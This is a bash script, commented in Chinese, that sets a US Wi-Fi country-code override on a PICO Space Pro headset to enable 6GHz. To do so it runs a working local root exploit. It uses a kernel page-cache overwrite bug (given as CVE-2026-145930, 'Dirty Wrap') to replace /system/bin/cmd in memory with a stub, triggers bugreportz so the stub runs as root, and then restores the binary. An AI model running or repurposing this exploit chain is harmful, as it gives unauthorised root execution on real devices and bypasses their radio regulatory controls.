#!/usr/bin/env bash
# SPDX-License-Identifier: GPL-2.0-only
# 6ghz-新固件1218后-apply.sh — PICO Space Pro（B3110）新固件（>= 20261218032653）6GHz 国家码工具
#
# 用法：
#   ./6ghz-新固件1218后-apply.sh            写入国家码 override = US（默认模式）
#   ./6ghz-新固件1218后-apply.sh --status   只读：显示国家码与当前连接频段，不改动任何东西
#   ./6ghz-新固件1218后-apply.sh --restore  只做还原：把被改写的系统程序写回原始内容
#
# 适用固件：2026-12-18 及之后系统（构建号 20261218032653）；旧固件请用根目录 6ghz-旧固件1218前-* 脚本。
#
# 可用环境变量覆盖：ADB=<adb 可执行文件路径>  SERIAL=<adb 设备序列号>
#
# 原理（全部只改内存，不刷分区、不解锁 Bootloader）：
#   1. 用 CVE-2026-145930（Dirty Wrap，kTLS 页缓存覆写）把 /system/bin/cmd 入口处的页缓存
#      换成一段小代码；这段代码对非 root 进程是空操作；
#   2. 运行 `bugreportz -s`，init 会以 root 启动 dumpstate，它启动约 1 秒后执行 cmd；
#   3. 小代码以 uid 0 执行 `service call wifi 51 s16 US`（WifiManager.setOverrideCountryCode）；
#   4. 用同一手法把 /system/bin/cmd 的原始字节写回，并用 md5 核对。
# override 只存在于本次开机，重启即失效；重启后再跑一次即可。
set -uo pipefail

MODE="apply"
case "${1:-}" in
    ""|--apply) MODE="apply" ;;
    --status)   MODE="status" ;;
    --restore)  MODE="restore" ;;
    -h|--help)  sed -n '3,18p' "$0" | sed 's/^# \{0,1\}//'; exit 0 ;;
    *) printf '未知选项: %s（可用 --status / --restore / --help）\n' "$1" >&2; exit 2 ;;
esac

PKG="$(cd "$(dirname "$0")" && pwd)"
COUNTRY="US"                       # 小代码里写死的值；换国家码需要改 src/stub_wifi.S 重新编译
D="/data/local/tmp/dw"             # 头显上的工作目录
TARGET="/system/bin/cmd"
WAIT_ROOT=420                      # 等待 root 执行的最长秒数
BUILD_OK="20261218032653"          # 实测通过的固件构建号
ORIG="71b2ad4b29c8958ce04c487cf665adfe"   # /system/bin/cmd 整文件 md5；系统升级后用 src/prep_target.py 重新获取

export MSYS_NO_PATHCONV=1 MSYS2_ARG_CONV_EXCL="*"

step() { printf '\n\033[36m== %s ==\033[0m\n' "$*"; }
ok()   { printf '\033[32m%s\033[0m\n' "$*"; }
warn() { printf '\033[33m%s\033[0m\n' "$*"; }
die()  { printf '\033[31m%s\033[0m\n' "$*" >&2; exit 1; }

# ---- 找 adb -------------------------------------------------------------------
ADB_BIN=""
if [ -n "${ADB:-}" ]; then
    ADB_BIN="$ADB"
else
    for c in "$PKG/platform-tools/adb.exe" "$PKG/platform-tools/adb" "$PKG/../platform-tools/adb.exe" "$PKG/../platform-tools/adb"; do
        [ -f "$c" ] && { ADB_BIN="$c"; break; }
    done
    [ -n "$ADB_BIN" ] || ADB_BIN="$(command -v adb.exe 2>/dev/null || command -v adb 2>/dev/null || true)"
fi
[ -n "$ADB_BIN" ] || die "找不到 adb（本目录或上一级的 platform-tools/ 下应有 adb.exe）"
case "$ADB_BIN" in
    [A-Za-z]:*) ;;
    *) ADB_BIN="$(cygpath -m "$ADB_BIN" 2>/dev/null || echo "$ADB_BIN")" ;;
esac

# 未指定序列号时：只有一台设备就直接用，多台则要求显式指定
SERIAL="${SERIAL:-}"
if [ -z "$SERIAL" ]; then
    n=$("$ADB_BIN" devices 2>/dev/null | tr -d '\r' | awk '/^List of devices attached/{f=1;next} f && NF>=2 && $1 !~ /^\*/ {c++} END{print c+0}')
    [ "$n" -ge 1 ] || die "未发现头显——检查数据线、USB 调试，以及头显上的「允许 USB 调试」弹窗"
    if [ "$n" -gt 1 ]; then
        SERIAL="$("$ADB_BIN" devices 2>/dev/null | tr -d '\r' | awk '/^List of devices attached/{f=1;next} f && $2=="device" && $1 !~ /adb-tls/ {print $1; exit}')"
        [ -n "$SERIAL" ] || die "检测到多台设备，请用 SERIAL=<序列号> 指定头显"
    fi
fi

adb() {
    if [ -n "$SERIAL" ]; then "$ADB_BIN" -s "$SERIAL" "$@"; else "$ADB_BIN" "$@"; fi
}
sh_() { adb shell "$@" 2>&1 | tr -d '\r'; }
md5_of() { sh_ "md5sum $TARGET" | awk '{print $1}'; }

wait_device() {
    local i st
    for i in $(seq 1 40); do
        st=$(adb get-state 2>/dev/null | tr -d '\r')
        [ "$st" = "device" ] && return 0
        [ "$i" = "1" ] && warn "等待头显就绪（USB 调试 / 授权弹窗）..."
        sleep 3
    done
    return 1
}

# ---- 把工具推送到头显 -----------------------------------------------------------
push_tools() {
    local f n=0
    sh_ "mkdir -p $D" >/dev/null
    for f in "$PKG"/device/*; do
        local src_f="$f"
        if command -v cygpath >/dev/null 2>&1; then
            src_f="$(cygpath -m "$f")"
        fi
        adb push "$src_f" "$D/$(basename "$f")" >/dev/null 2>&1 \
            || die "推送 $(basename "$f") 失败（USB 连接异常？）"
        n=$((n + 1))
    done
    sh_ "chmod 755 $D/dw $D/dropfile $D/pcstat $D/directread" >/dev/null
    echo "  已部署 $n 个文件到 $D"
}

# ---- 还原：用同一手法写回原始字节 ------------------------------------------------
restore() {
    local cur
    cur=$(md5_of)
    if [ "$cur" = "$ORIG" ]; then
        ok "  $TARGET 完好（md5 一致）"
        return 0
    fi
    warn "  $TARGET 页缓存与原始内容不一致（$cur），写回原始字节..."
    sh_ "cd $D && ./dw $TARGET ./orig_cmd.bin" | tail -1
    cur=$(md5_of)
    if [ "$cur" = "$ORIG" ]; then
        ok "  已还原：$TARGET 与磁盘原件一致"
    else
        warn "  还原失败（md5 $cur）——重启头显即可恢复 $TARGET"
        return 1
    fi
}

show_status() {
    echo "-- 国家码（mOverrideCountryCode 为 US 表示 override 生效中）--"
    sh_ "dumpsys wifi | grep -E 'mOverrideCountryCode|mDriverCountryCode:|currentCountryCode' | sort -u | head -4" | sed 's/^/    /'
    echo "-- 当前连接 --"
    sh_ "cmd wifi status 2>&1 | grep -E 'Wifi is (connected to|disabled|not connected)|^WifiInfo:'" \
        | grep -oE 'Wifi is (connected to "[^"]+"|disabled|not connected)|Frequency: [0-9]+MHz|Wi-Fi standard: [0-9a-z]+|Tx Link speed: [0-9]+Mbps' \
        | awk '!seen[$0]++' | sed 's/^/    /'
}

# ---- 设备就绪与身份 -------------------------------------------------------------
step "连接设备"
wait_device || die "头显未就绪（超时）"
[ -n "$SERIAL" ] && echo "序列号: $SERIAL"
model=$(sh_ "getprop ro.product.model" | head -1)
build=$(sh_ "getprop ro.build.version.incremental" | head -1)
echo "设备: ${model:-unknown}  构建: ${build:-unknown}"
[ "$model" = "B3110" ] || die "设备型号不是 B3110（$model），已中止"
[ "$build" = "$BUILD_OK" ] || warn "构建号 $build 未经实测（实测通过的是 $BUILD_OK）：程序会继续，但 md5 不一致时会拒绝写入"

step "部署工具"
push_tools

case "$MODE" in
    status)
        step "当前状态（只读）"
        show_status
        exit 0 ;;
    restore)
        step "还原 $TARGET"
        restore
        exit $? ;;
esac

# ---- 写入模式 -------------------------------------------------------------------
step "前置检查"
cur=$(md5_of)
[ "$cur" = "$ORIG" ] || { warn "$TARGET 不是原始状态（md5 $cur）"; die "系统升级后需重新准备：见 README「系统升级之后」；若只是上次中断，先运行 --restore"; }
ok "  $TARGET 为原始状态"
# (grep -c rather than -q: -q closes the pipe early and dumpsys complains about it)
if [ "$(sh_ "dumpsys wifi | grep -c 'mOverrideCountryCode: $COUNTRY'" | head -1)" != "0" ]; then
    step "国家码已是 $COUNTRY，无需重复触发"
    show_status
    exit 0
fi
sh_ "rm -f $D/done $D/id.txt $D/ret.txt"

trap 'echo; step "还原（无论成败都会执行）"; restore' EXIT

step "覆写 $TARGET 的页缓存（仅内存）"
out=$(sh_ "cd $D && ./dw $TARGET ./stub_cmd.bin")
echo "$out" | tail -2 | head -1 | sed 's/^/  /'
echo "$out" | grep -q "page cache overwritten" || { warn "覆写未完成："; echo "$out" | sed 's/^/  /'; exit 1; }
BAD=$(md5_of)

step "触发 bugreportz（init 以 root 启动 dumpstate）"
adb shell bugreportz -s > /dev/null 2>&1 &
TRIG=$!
echo "  bugreportz 拉起 dumpstate 的快慢不稳定（几秒到约 2 分钟），属正常；最长等待 ${WAIT_ROOT}s"

step "等待 root 执行"
rooted=1 reapplied=0
for _ in $(seq 1 $((WAIT_ROOT / 2))); do
    if sh_ "logcat -d -s DirtyWrap | grep -q ' ROOT '" 2>/dev/null; then rooted=0; break; fi
    # 被改写的页是干净页，内存紧张时可能被回收；一旦漂回原样就补写一次
    if [ "$(md5_of)" != "$BAD" ]; then
        sh_ "cd $D && ./dw $TARGET ./stub_cmd.bin" >/dev/null 2>&1
        reapplied=$((reapplied + 1))
    fi
    sleep 2
done
[ "$rooted" = "0" ] && kill "$TRIG" 2>/dev/null

echo "-- 执行记录（logcat，tag = DirtyWrap）--"
sh_ "logcat -d -s DirtyWrap | grep -E ' (hit|ROOT) cmd' | sed -E 's/^([0-9-]+ [0-9:.]+) +[0-9]+ +[0-9]+ I DirtyWrap: /\1 /' | tail -4" | sed 's/^/  /'
sh_ "logcat -d -b all | grep -E 'DW-NOSH' | tail -3" | sed 's/^/  /'

step "还原 $TARGET"
restore
trap - EXIT
# root 写下的 0600 文件 shell 读不了，证据在上面 logcat 里；目录属主是 shell，可以删
sh_ "rm -f $D/done $D/id.txt $D/ret.txt"

if [ "$rooted" != "0" ]; then
    warn "整体结论：失败（退出码 1）——未观察到 root 执行。可重启头显后重试；若持续失败，说明该内核已修补此漏洞。"
    exit 1
fi
ok "整体结论：已以 root 写入国家码 override = $COUNTRY（退出码 0）"

step "结果"
sleep 3
show_status
echo "  · override 到下次重启失效，重启后重新运行本工具即可。"
echo "  · Frequency ≥ 5925MHz 即表示连在 6GHz；仅凭国家码读数不能判断实际频段。"
echo "  · 提示：「cmd wifi list-scan-results」对 shell 隐藏 6GHz 条目，别用它判断。"
exit 0
